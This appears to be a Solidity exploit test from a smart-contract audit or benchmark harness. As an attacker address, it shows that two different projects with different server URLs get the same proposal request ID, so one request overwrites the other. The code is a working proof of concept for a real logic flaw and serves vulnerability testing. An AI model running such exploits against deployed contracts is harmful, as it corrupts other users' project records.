// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");
        string memory rec = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://server-a.example";
        string memory url2 = "https://server-b.example";

        vm.startPrank(attacker);
        bytes32 id1 = blueprint.createProjectIDAndProposalRequest(p1, rec, url1);
        bytes32 id2 = blueprint.createProjectIDAndProposalRequest(p2, rec, url2);
        vm.stopPrank();

        assertEq(id1, id2, "requestID collision despite different serverURL/projectId");
        assertEq(blueprint.getLatestProposalRequestID(attacker), id2, "latest request overwritten");

        (, bytes32 req1,) = blueprint.getProjectInfo(p1);
        (, bytes32 req2,) = blueprint.getProjectInfo(p2);
        assertEq(req1, id1, "project one request mismatch");
        assertEq(req2, id2, "project two request mismatch");
        assertEq(req1, req2, "projects share colliding requestID");
    }
}
